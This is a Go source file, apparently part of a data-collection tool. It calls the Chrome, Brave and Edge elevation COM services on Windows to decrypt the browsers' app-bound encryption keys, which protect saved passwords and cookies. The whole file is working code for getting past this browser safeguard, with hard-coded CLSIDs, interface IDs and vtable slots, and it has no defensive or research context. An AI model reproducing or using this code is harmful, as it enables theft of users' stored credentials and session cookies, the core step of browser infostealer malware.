package collect

import (
	"encoding/base64"
	"errors"
	"fmt"
	"runtime"
	"syscall"
	"unsafe"

	"golang.org/x/sys/windows"
)

// App-bound encryption (Chrome 127+, Brave): the AES key in "Local State" is
// wrapped by a machine-wide COM service. DecryptData unwraps it under SYSTEM
// then user DPAPI, gated by caller-path validation.
//
// Interface layout (from elevation_service_idl.idl):
//   IUnknown        slots 0-2
//   Chrome/Brave    RunRecoveryCRXElevated 3, EncryptData 4, DecryptData 5
//   Edge            +3 base methods 3-5, RunRecovery 6, EncryptData 7, DecryptData 8

type guid struct {
	d1 uint32
	d2 uint16
	d3 uint16
	d4 [8]byte
}

type abeParams struct {
	clsid guid
	iids  []guid // v1 then v2; browsers register one or the other
	slot  uintptr
}

var (
	chromeABE = &abeParams{
		clsid: guid{0x708860E0, 0xF641, 0x4611, [8]byte{0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B}},
		iids: []guid{
			{0x463ABECF, 0x410D, 0x407F, [8]byte{0x8A, 0xF5, 0x0D, 0xF3, 0x5A, 0x00, 0x5C, 0xC8}},
			{0x1BF5208B, 0x295F, 0x4992, [8]byte{0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38}},
		},
		slot: 5,
	}
	braveABE = &abeParams{
		clsid: guid{0x576B31AF, 0x6369, 0x4B6B, [8]byte{0x85, 0x60, 0xE4, 0xB2, 0x03, 0xA9, 0x7A, 0x8B}},
		iids: []guid{
			{0xF396861E, 0x0C8E, 0x4C71, [8]byte{0x82, 0x56, 0x2F, 0xAE, 0x6D, 0x75, 0x9C, 0xE9}},
			{0x1BF5208B, 0x295F, 0x4992, [8]byte{0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38}},
		},
		slot: 5,
	}
	edgeABE = &abeParams{
		clsid: guid{0x1FCBE96C, 0x1697, 0x43AF, [8]byte{0x91, 0x40, 0x28, 0x97, 0xC7, 0xC6, 0x97, 0x67}},
		iids: []guid{
			{0xC9C2B807, 0x7731, 0x4F34, [8]byte{0x81, 0xB7, 0x44, 0xFF, 0x77, 0x79, 0x52, 0x2B}},
			{0x8F7B6792, 0x784D, 0x4047, [8]byte{0x84, 0x5D, 0x17, 0x82, 0xEF, 0xBE, 0xF2, 0x05}},
		},
		slot: 8,
	}

	modOle32     = windows.NewLazySystemDLL("ole32.dll")
	modOleAut32  = windows.NewLazySystemDLL("oleaut32.dll")
	procCoInit   = modOle32.NewProc("CoInitializeEx")
	procCoUninit = modOle32.NewProc("CoUninitialize")
	procCoCreate = modOle32.NewProc("CoCreateInstance")
	procCoBlank  = modOle32.NewProc("CoSetProxyBlanket")
	procAllocB   = modOleAut32.NewProc("SysAllocStringByteLen")
	procFreeB    = modOleAut32.NewProc("SysFreeString")
	procBStrLen  = modOleAut32.NewProc("SysStringByteLen")
)

const (
	clsctxLocalServer     = 0x4
	coinitApartmentThread = 0x2
	rpcAuthnDefault       = 0xFFFFFFFF
	rpcAuthzDefault       = 0xFFFFFFFF
	rpcAuthnPktPrivacy    = 6
	rpcImpImpersonate     = 3
	eoacDynamicCloaking   = 0x20
)

// decryptABEKey unwraps an app_bound_encrypted_key value (base64, 4-byte prefix).
func decryptABEKey(b64 string, p *abeParams) ([]byte, error) {
	raw, err := base64.StdEncoding.DecodeString(b64)
	if err != nil || len(raw) < 8 {
		return nil, errors.New("bad app-bound key")
	}
	blob := raw[4:]

	runtime.LockOSThread()
	defer runtime.UnlockOSThread()
	if hr, _, _ := procCoInit.Call(0, coinitApartmentThread); int32(hr) < 0 {
		return nil, fmt.Errorf("CoInitializeEx 0x%x", uint32(hr))
	}
	defer procCoUninit.Call()

	var elevator unsafe.Pointer
	var hr uintptr
	var lastHR uint32
	for i := range p.iids {
		hr, _, _ = procCoCreate.Call(
			uintptr(unsafe.Pointer(&p.clsid)), 0, clsctxLocalServer,
			uintptr(unsafe.Pointer(&p.iids[i])), uintptr(unsafe.Pointer(&elevator)),
		)
		lastHR = uint32(hr)
		if int32(hr) >= 0 && elevator != nil {
			break
		}
		elevator = nil
	}
	if elevator == nil {
		return nil, fmt.Errorf("CoCreateInstance 0x%x", lastHR)
	}
	defer release(elevator)

	procCoBlank.Call(uintptr(elevator), rpcAuthnDefault, rpcAuthzDefault, ^uintptr(0),
		rpcAuthnPktPrivacy, rpcImpImpersonate, 0, eoacDynamicCloaking)

	bstr, _, _ := procAllocB.Call(uintptr(unsafe.Pointer(&blob[0])), uintptr(len(blob)))
	if bstr == 0 {
		return nil, errors.New("SysAllocStringByteLen failed")
	}
	defer procFreeB.Call(bstr)

	var out unsafe.Pointer
	var lastErr uint32
	vt := *(*unsafe.Pointer)(elevator)
	fn := *(*uintptr)(unsafe.Add(vt, p.slot*unsafe.Sizeof(uintptr(0))))
	hr, _, _ = syscall.SyscallN(fn, uintptr(elevator), bstr,
		uintptr(unsafe.Pointer(&out)), uintptr(unsafe.Pointer(&lastErr)))
	if int32(hr) < 0 {
		return nil, fmt.Errorf("DecryptData 0x%x (err %d)", uint32(hr), lastErr)
	}
	if out == nil {
		return nil, errors.New("empty result")
	}
	defer procFreeB.Call(uintptr(out))

	n, _, _ := procBStrLen.Call(uintptr(out))
	key := make([]byte, n)
	copy(key, unsafe.Slice((*byte)(out), n))
	return key, nil
}

func release(p unsafe.Pointer) {
	vt := *(*unsafe.Pointer)(p)
	fn := *(*uintptr)(unsafe.Add(vt, 2*unsafe.Sizeof(uintptr(0))))
	syscall.SyscallN(fn, uintptr(p))
}
